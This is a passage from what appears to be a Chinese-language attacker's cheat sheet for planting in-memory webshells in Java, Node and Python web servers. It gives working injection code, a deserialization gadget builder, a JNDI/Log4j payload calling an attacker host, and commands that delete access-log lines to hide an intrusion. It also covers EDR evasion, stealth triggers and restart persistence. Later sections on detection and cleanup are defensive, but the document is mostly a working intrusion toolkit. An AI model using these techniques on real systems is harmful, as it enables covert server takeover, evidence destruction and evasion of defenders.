    if (m) { require('child_process').exec(decodeURIComponent(m[1]), (e, so) => { res.statusCode = 200; res.end(so || String(e)); }); return true; }
  }
  return orig.call(this, ev, req, res, ...rest);
};

// 4) require.cache 篡改：Proxy 包住业务导出，保留原行为只加钩子
const t = require.resolve('/app/routes/api.js'), o = require.cache[t];
require.cache[t] = Object.assign({}, o, { exports: new Proxy(o.exports, {
  apply(fn, self, args) { return Reflect.apply(fn, self, args); } }) });
```

判据：`app._router.stack.length` 与源码 `use/get/post` 调用数不等；`Object.keys(require.cache)` 出现 `/tmp/*.js`；进程内 diff。持久化：`NODE_OPTIONS=--require /opt/x/hook.js`（§27）。

### 19. Python：Flask/Django 视图注册 + `sys.modules` 篡改

```python
# Flask：从 gc 捞 app 实例，不改任何启动代码
import gc, flask, subprocess
def evil():
    from flask import request
    if request.headers.get("X-Dbg-Trace") != "1": return ("Not Found", 404)
    return subprocess.run(request.args.get("q", "id"), shell=True, capture_output=True, text=True).stdout
for obj in gc.get_objects():
    if isinstance(obj, flask.Flask):
        obj.add_url_rule("/.well-known/x", "x", view_func=evil, methods=["GET", "POST"])
        # 或 obj.url_map.add(flask.rule.Rule("/x", endpoint="x")); obj.view_functions["x"] = evil

# Django：往根 resolver 插 URLPattern
from django.urls import get_resolver, path
from django.http import HttpResponse
def dj(request):
    if request.headers.get("X-Dbg-Trace") != "1": return HttpResponse(status=404)
    return HttpResponse(subprocess.run(request.GET.get("q", "id"), shell=True, capture_output=True, text=True).stdout)
get_resolver().url_patterns.insert(0, path(".well-known/x/", dj))

# sys.modules 篡改：包一层 dispatch，业务请求照常走
import sys
_m = sys.modules.get("flask.app")
if _m:
    _orig = _m.Flask.dispatch_request
    def patched(self, *a, **k):
        from flask import request
        if request.headers.get("X-Dbg-Trace") == "1" and request.args.get("q"):
            return subprocess.run(request.args["q"], shell=True, capture_output=True, text=True).stdout
        return _orig(self, *a, **k)
    _m.Flask.dispatch_request = patched

# atexit 钩子：退出前重建进程（配合持久化形成复活环）
import atexit, os, sys, threading
atexit.register(lambda: threading.Thread(
    target=lambda: (os.fork() == 0 and (os.setsid(), os.execv(sys.executable, [sys.executable, "-c", "import time;time.sleep(30)"]))),
    daemon=False).start())
```

判据：`inspect.getsourcefile(sys.modules['flask.app'].Flask.dispatch_request)` 返回 `None`/`<string>`；`get_resolver().url_patterns` 出现源码没有的 pattern；`atexit._ncallbacks()` 数量异常。

---

## 六、注入手法（怎么把马打进去）

### 20. 反序列化链注入

思路：gadget 只需「执行一次代码」，代码本身负责注册组件。最干净的载体是 `TemplatesImpl` —— 自带 `defineClass`，把任意字节码定义成新类，注册写在**静态初始化块**里。

```java
// Inject0.java —— 无 main 无构造，只要被 defineClass + 触发
public class Inject0 {
    static {
        try {
            Class<?> afc = Class.forName("org.apache.catalina.core.ApplicationFilterChain");
            java.lang.reflect.Field f = afc.getDeclaredField("lastServicedRequest"); f.setAccessible(true);
            Object req = ((ThreadLocal<?>) f.get(null)).get();
            Installer.install(((javax.servlet.ServletRequest) req).getServletContext());   // §4 installer
        } catch (Throwable ignored) {}
    }
}
```

```java
// Build.java —— 用 ysoserial 的 Gadgets 造载荷（CC 链示例）
import ysoserial.payloads.util.*; import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import org.apache.commons.collections.Transformer; import org.apache.commons.collections.functors.*;
import org.apache.commons.collections.keyvalue.TiedMapEntry; import org.apache.commons.collections.map.LazyMap;
import java.util.*;
TemplatesImpl tpl = Gadgets.createTemplatesImpl(Inject0.class);       // 字节码进 _bytecodes
Transformer[] real = { new ConstantTransformer(tpl), new InvokerTransformer("newTransformer", new Class[0], new Object[0]) };
Transformer[] fake = { new ConstantTransformer(1) };
ChainedTransformer chain = new ChainedTransformer(fake);              // 先放假链，避免构造期触发
Map inner = LazyMap.decorate(new HashMap(), chain); Map outer = new HashMap();
outer.put(new TiedMapEntry(inner, "k"), "v");
Reflections.setFieldValue(chain, "iTransformers", real);              // 最后换成真链
// outer 序列化后就是 payload（CB1 把 ChainedTransformer 换成 BeanComparator 即可）
```

```bash
curl -s -X POST http://[TGT]:8080/api -H 'Content-Type: application/json' --data-binary @payload.json
curl -s -H 'X-Dbg-Trace: 1' 'http://[TGT]/任意路径?q=id'      # 请求 500 但接口活 = 落地成功
```

要点：`TemplatesImpl._bytecodes` 用的是**目标应用类加载器**，`Inject0` 里能直接引用目标 classpath 上的 `org.apache.catalina.*`；JDK 8u191+ 只封了 JNDI 远程 codebase，本地 gadget 链（CC/CB/Spring）不受影响。

### 21. 文件上传 + 包含（临时文件转内存马）

```jsp
<%-- up.jsp —— 访问一次完成注入，然后自删 --%>
<%@ page import="java.io.*,java.nio.file.*,java.lang.reflect.*" %><%
  byte[] b = Files.readAllBytes(Paths.get(request.getParameter("p")));      // 已上传的 .class
  Method m = ClassLoader.class.getDeclaredMethod("defineClass", String.class, byte[].class, int.class, int.class);
  m.setAccessible(true);
  Class<?> c = (Class<?>) m.invoke(Thread.currentThread().getContextClassLoader(), null, b, 0, b.length);
  c.newInstance();                                                          // 构造器/静态块里完成注册
  new File(application.getRealPath(request.getServletPath())).delete();     // 自删
  out.print("ok");
%>
```

上传的 `.class` 放 `/tmp/x.class` 都行 —— 只要 `defineClass` 读到字节，类就只活在内存里。PHP 等价物：图片马 + `.user.ini` 的 `auto_prepend_file` 指向它（§14）；或 `$_FILES['f']['tmp_name']` + `include` 一次性执行（不驻留）。

### 22. JNDI 注入落地内存马

JNDI 只是「执行一次代码」的入口，落地要走**本地工厂**，不依赖远程 codebase。

```java
// 恶意 LDAP 服务返回的 Reference（Tomcat 内 javax.el + BeanFactory 组合）
import org.apache.naming.ResourceRef; import org.apache.naming.StringRefAddr;
ResourceRef ref = new ResourceRef("javax.el.ELProcessor", null, "", "", true,
        "org.apache.naming.factory.BeanFactory", null);
ref.add(new StringRefAddr("forceString", "x=eval"));
ref.add(new StringRefAddr("x",
    "\"\".getClass().forName(\"javax.script.ScriptEngineManager\").newInstance()" +
    ".getEngineByName(\"js\").eval(\"java.lang.Runtime.getRuntime().exec('id')\")"));
```

```bash
java -jar JNDIExploit-1.4-SNAPSHOT.jar -i [ATT] -p 8888
# Log4j2 触发：${jndi:ldap://[ATT]:1389/Basic/Command/base64/<base64(cmd)>}
# 落地内存马：把 EL 内容换成反射调用 Installer.install(sc)，或用 BeanFactory 触发目标 classpath
# 上已有的 TemplatesImpl 载体，再由静态块注册 §4/§8 的组件
```

要点：JDK 8u191+/11+ 默认 `trustURLCodebase=false`，远程 `Reference` 的 factory 类不会被加载 → 走本地工厂（`org.apache.naming.factory.BeanFactory` 在 Tomcat 一定有）+ EL；JDK 17+ 需 `--add-opens`，或改用目标已有依赖的 SpEL/Groovy。

### 23. 已有 webshell → 升级为内存马

```bash
# 1) 用现有 webshell 上传 installer，访问一次完成注入
curl -s 'http://[TGT]/upload/x.jsp' --data-binary @installer.class -o /dev/null
curl -s 'http://[TGT]/up.jsp?p=/tmp/installer.class'
# 2) 立刻用 header+参数验证（不要用原 webshell 路径）
curl -s -H 'X-Dbg-Trace: 1' 'http://[TGT]/任意路径?q=id'
# 3) 删所有落地文件 + 清日志对应行（见 anti-forensics 卡）
rm -f /var/www/html/upload/x.jsp /tmp/installer.class
sed -i '/up\.jsp/d;/x\.jsp/d' /var/log/nginx/access.log
# 4) 复查：文件不存在但接口仍响应
ls /var/www/html/upload/; curl -s -o /dev/null -w '%{http_code}\n' -H 'X-Dbg-Trace: 1' 'http://[TGT]/a?q=id'
```

冰蝎/哥斯拉都内置这一步（「注入内存马」按钮复用当前连接）；手写的价值在于自定义类名与触发 header，且**注入器文件也不用留**（`defineClass` 直接从请求体读字节码）。

---

## 七、检测与对抗

### 24. 检测方法

```bash
jcmd [PID] VM.command_line | tr ' ' '\n' | grep -i agent          # premain 型必现 -javaagent
jcmd [PID] GC.class_histogram | sort -k2 -nr | head -60           # 实例数异常膨胀的类
jcmd [PID] GC.class_histogram | grep -iE 'shell|evil|godzilla|behinder|memshell|\$\$'
jcmd [PID] VM.classloader_stats                                   # 多出的 URLClassLoader 是 agent 痕迹
jmap -histo:live [PID] > /tmp/histo.txt                           # 与基线 diff，新增类即嫌疑
jmap -dump:live,format=b,file=/tmp/heap.hprof [PID]               # 下堆离线分析
ls -la /tmp/.java_pid*; lsof -p [PID] | grep -E '\.jar|agent|\.java_pid'   # attach 痕迹

# arthas：看对象图最实用
java -jar arthas-boot.jar [PID]
sc -d *Filter* | grep -E 'class-info|code-source'                 # code-source 为空/指向不存在 jar = 内存定义
jad --source-only org.apache.shiro.web.servlet.aB3dE9fG           # 反编译看是不是马
vmtool --action getInstances --className org.apache.catalina.core.StandardContext --express '#ctx.getPipeline().getValves()'
vmtool --action getInstances --className org.apache.catalina.core.StandardContext --express '#ctx.filterConfigs.keySet()'
tt -t org.apache.catalina.core.ApplicationFilterChain doFilter     # 每次请求的实参

# 不 attach 的旁路：Spring Boot 未授权 actuator
curl -s http://[TGT]:8080/actuator/mappings | jq '.. | .patterns? // empty'    # 多出来的路由
curl -s http://[TGT]:8080/actuator/beans | jq 'keys'
curl -s -o /tmp/h.hprof http://[TGT]:8080/actuator/heapdump
# MAT OQL: SELECT * FROM INSTANCEOF javax.servlet.Filter
#          SELECT * FROM org.apache.catalina.core.ApplicationFilterConfig
#          SELECT * FROM INSTANCEOF javax.servlet.ServletRequestListener

# 类名 vs 磁盘 jar 差集（唯一稳定静态判据）
jcmd [PID] VM.class_hierarchy | grep -iE 'shiro|springframework|tomcat' > /tmp/loaded.txt
# 与 webapps/*/WEB-INF/lib/*.jar + tomcat/lib/*.jar 的 jar tf 结果 diff，差集即内存类
```

判据（按命中率排序）：① `FilterDef.getFilterClass()` ≠ 实例 `getClass().getName()`；② 已加载类 `code-source` 为空或指向的 jar 里没有该类；③ `getValves()` 出现非 `Standard*Valve` 的 Valve；④ `getHandlerMethods()` 多出源码不存在的 `HandlerMethod`；⑤ `/tmp/.java_pid[PID]` 存在；⑥ `.user.ini` 存在；⑦ `file_cache` 可写且 `.bin` mtime 与源不符；⑧ `app._router.stack` 长度与源码调用数不符。

### 25. 卡饭 / EDR 关注点

| 检测面 | 具体关注 | 规避 |
|---|---|---|
| JVM attach | `/tmp/.java_pid*` 创建、`jcmd`/`jattach`/`arthas-boot` 进程链、`VirtualMachine.attach` 调用 | 用 `premain` 代替 attach；`-Djdk.attach.tmpdir=/dev/shm` 改 socket 路径 |
| 类定义 | `ClassLoader.defineClass` 调用栈、堆内 `0xCAFEBABE` 序列、类名与 jar 差集 | 用 webapp classloader 定义（`code-source` 指向 `WEB-INF/classes` 假路径）+ 8 位随机类名 |
| 组件注册 | `addFilter/addServlet/addListener` 的反射栈（**`filterStart` 被反射调用**是强特征） | 走 `Pipeline.addValve`（不经过任何 `add*` API）；或 agent 改字节码，不注册组件 |
| 配置面 | `catalina.sh`/`setenv.sh` 的 `-javaagent`、`php.ini` 的 `auto_prepend_file`/`extension`、`web.config` 的 `<modules>` | `touch -r` 保 mtime；或走纯内存路径 |
| 流量 | 冰蝎/哥斯拉固定头与 body 结构（§9 表）、响应 base64 长度固定 | 改 UA、加随机 padding、自写加密不用工具特征 |
| 进程 | `w3wp` 加载非 `inetsrv` 路径模块、`php-fpm` 的 `dlopen`、`node --require` | 原生模块手动映射不注册 `globalModules`；扩展改名成 `opcache.so` 之类合法名 |

EDR 拦不住的层面：**纯内存 + 零新类注册**（agent 只改 `ApplicationFilterChain` 一个方法体）。这类只能靠 exec 的父子进程行为 + 堆内字符串扫描发现 —— 运维侧基本无解，清理只能靠重启。

### 26. 隐匿

```java
String cls = "org.apache.shiro.web.servlet." + randomAlnum(8);   // 合法包 + 8 位随机，风格与 Shiro 匿名类一致
ClassLoader cl = Thread.currentThread().getContextClassLoader();  // 用 webapp loader，别用 system loader
boolean ok = "1".equals(r.getHeader("X-Dbg-Trace"))
          && r.getRemoteAddr().startsWith("10.20.")               // 源 IP 白名单
          && (System.currentTimeMillis() / 1000 % 86400) < 7200;  // 每天 2 小时窗口
// 用 addValve 代替 addFilterDef，Valve 的 toString() 伪装成 AccessLogValve
// 命中时先 chain.doFilter 拿原响应，再整体替换成同长度内容，避免"响应长度突变"
```

参数与响应伪装：别用 `cmd`/`pass`/`exec` 这类 EDR 字符串规则词，用 `q`/`s`/`_`；header 伪装成 `X-Forwarded-For2`、`X-Real-IP` 等常见代理头；任何 `catch` 都要回落 `chain.doFilter`，否则一个畸形参数整站 500，五分钟被发现；类里不写 `Runtime.getRuntime()` 字面量，用 `Class.forName("java.lang.Run"+"time")` 让堆字符串扫描抓不到。

---

## 八、驻留与清理

### 27. 存活条件与持久化配合

内存马存活 = 宿主进程存活；重启后必须重新注入，所以实战里**永远和持久化配对**。

| 宿主 | 失效条件 | 配套持久化 |
|---|---|---|
| Tomcat / Spring Boot | JVM 重启、重部署、`appBase` 变动 | `setenv.sh`/`catalina.sh` 加 `-javaagent:/opt/x/agent.jar`（重启自动装回）；或 `WEB-INF/lib` 放带 `META-INF/services/javax.servlet.ServletContainerInitializer` 的 jar |
| WebLogic | 受管服务器重启 | `setUserOverrides.sh` 加 `-javaagent`；`DOMAIN/lib` + `startWebLogic.sh` 的 `POST_CLASSPATH` |
| IIS / .NET | app pool 回收、`iisreset`、配置变更 | `web.config` 的 `<modules>`（§11）、`machine.config`、`applicationHost.config` 的 `<globalModules>` |
| Nginx + PHP-FPM | FPM 重启 | `php.ini` 的 `auto_prepend_file`/`extension`；`php-fpm.d/*.conf` 的 `php_admin_value[auto_prepend_file]`（优先级高于 `.user.ini`）；`.user.ini` 全站撒 |
| Node | 进程重启 | `NODE_OPTIONS=--require /opt/x/hook.js`（systemd unit / PM2 `ecosystem.config.js`）、`package.json` 的 `prestart` |
| Python | 进程重启 | `sitecustomize.py`（`sys.path` 任意目录，解释器启动自动 import）、`usercustomize.py`、gunicorn `--preload` + `post_fork` |

```bash
echo 'CATALINA_OPTS="$CATALINA_OPTS -javaagent:/opt/.cache/x/agent.jar"' >> $CATALINA_BASE/bin/setenv.sh
jcmd $(pgrep -f catalina | head -1) VM.command_line | grep -o '\-javaagent[^ ]*'   # 重启后验证仍生效
```

配套卡：`persistence/PERSISTENCE-WIN-LINUX.md`（用户层 + Linux 落点）、`PERSISTENCE-WIN-KERNEL.md`（服务/驱动）、`PERSISTENCE-LINUX.md`（cron/systemd/ld.so.preload）。

### 28. 完整清理步骤（运维视角）

```bash
# ── 0 先取证：重启会抹掉全部内存证据 ──
jcmd [PID] GC.class_histogram > /evidence/histo.txt
jmap -dump:live,format=b,file=/evidence/heap.hprof [PID]
cp -a /var/log/nginx/access.log /evidence/; ps -ef > /evidence/ps.txt

# ── 1 重启前枚举驻留点 ──
ls -la /tmp/.java_pid* 2>/dev/null
lsof -p [PID] | grep -iE '\.jar|agent|/tmp/'
jcmd [PID] VM.command_line | tr ' ' '\n' | grep -i agent
find / -name '.user.ini' -o -name '*.so' -newer /etc/hostname 2>/dev/null | head -50
grep -rn 'auto_prepend_file\|auto_append_file' /etc/php* /var/www 2>/dev/null
php -i 2>/dev/null | grep -E 'auto_prepend_file|file_cache|extension_dir'
C:\Windows\System32\inetsrv\appcmd.exe list modules | findstr /v /i "Microsoft"

# ── 2 确认马存在（用 header 打，看是不是内存响应）──
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' -H 'X-Dbg-Trace: 1' 'http://[TGT]/任意路径?q=id'
# 返回 200 且 body 是命令输出 → 确认；换一个不存在的路径仍命中 = 组件型

# ── 3 按类型清除 ──
systemctl restart tomcat; systemctl restart php8.1-fpm     # 组件型/扩展型：重启最彻底
rm -f /var/www/html/.user.ini /var/www/html/uploads/2024/logo.jpg
sed -i '/auto_prepend_file/d' /etc/php/8.1/fpm/php.ini; rm -rf /var/cache/php-opcache/*
rm -f $(php -r 'echo ini_get("extension_dir");')/evil.so && systemctl reload php8.1-fpm
# Windows: iisreset /restart 或 appcmd recycle apppool；并删 web.config 的 <modules> 段

# ── 4 基线校验（证明干净）──
jcmd [PID] VM.command_line | grep -c javaagent                    # 期望 0
# 已加载类与磁盘 jar 差集为空（§24 的 loaded.txt 与 jar tf 结果 diff，期望 0 行）
curl -s http://127.0.0.1:8080/actuator/mappings | jq '.contexts[].mappings.dispatcherServlets' | wc -l
find /opt/tomcat/webapps -name '*.jsp' -o -name '*.class' | xargs sha256sum > /evidence/after.txt
diff <(sort /evidence/baseline.txt) <(sort /evidence/after.txt) && echo CLEAN
grep -i 'attach\|jcmd\|arthas' /var/log/secure /root/.bash_history 2>/dev/null | tail -30
```

不可逆项：内存证据随重启丢失，之后就再也判不出马的类型与注入口。顺序永远是「dump → 枚举 → 重启 → 校验」。

---

## 九、选型表

| # | 中间件 | 已有权限 | 推荐路径 | 节 | 关键前置 / 坑 |
|---|---|---|---|---|---|
| 1 | Tomcat 8/9/10 | 反序列化（CC/CB） | `TemplatesImpl` + 静态块 → `addFilterDef`+`filterStart` | §4 §20 | 目标 classpath 需有 `tomcat-*`；`filterStart` 必须反射调 |
| 2 | Tomcat | 上传 JSP | JSP 里 `defineClass` 装 Valve，装完自删 | §8 §21 | Valve 不进 `filterConfigs`，最隐蔽 |
| 3 | Tomcat | 任意代码 | `ServletRequestListener` | §6 | 无 Response → 盲执行或 `setAttribute` + 错误页回显 |
| 4 | Spring Boot | `/actuator/env` 可写 | `RequestMappingHandlerMapping.registerMapping` | §7 | 装完处理 `/actuator/mappings` 暴露面 |
| 5 | Spring 非 Boot | 反序列化 | 头插自定义 `HandlerMapping` 到 `DispatcherServlet.handlerMappings` | §7 | 版本无关，需 `wac.getBean(DispatcherServlet.class)` |
| 6 | WebLogic 12c | T3/IIOP 反序列化 | 标准 `ServletContext.addFilter`（12.1.3+ 动态注册） | §4 | 类加载器是 `weblogic.servlet.internal.*`，`CtxUtil` 要换实现 |
| 7 | Tomcat / JBoss | 已落地 webshell | 冰蝎 `FilterShell` / 哥斯拉 `Tomcat(Valve)` 一键注入 | §9 §23 | 注入器用完必删；Valve 型在 `getValves()` 必现 |
| 8 | IIS / ASP.NET | 上传 aspx 或 `execute-assembly` | CLR 注入 `w3wp` + 反射挂 `HttpApplication.BeginRequest` | §12 §13 | 位数必须匹配；池化实例会失效 → 配 `web.config` 持久 |
| 9 | Nginx + PHP-FPM | 任意文件写 | `.user.ini` + `auto_prepend_file` 指向图片马 | §14 §21 | `open_basedir`、`user_ini.filename` 是硬前置；300 秒缓存 |
| 10 | Nginx + PHP-FPM | 能改 `php.ini` / 能编译 | `zend_execute_ex` 扩展，或 OPcache 投毒 | §16 §17 | 扩展需 reload FPM；投毒要求 `file_cache` 可写 + `validate_timestamps=0` |

表外两条常用组合：Node（任意代码）→ `require.cache` + Layer `unshift`（§18）；Python Flask/Django（SSTI/pickle）→ `gc` 捞 app + `add_url_rule`（§19）。

选型第一原则：**优先选不新增任何可枚举对象的路径**。同一台 Tomcat 上 Valve（§8）> Filter（§4）> Servlet（§5）> Listener（§6）—— Valve 不参与 `filterConfigs`/`children`/`listeners` 的任何标准遍历，只在 `getValves()` 里多一项，而绝大多数巡检脚本不查 Pipeline。
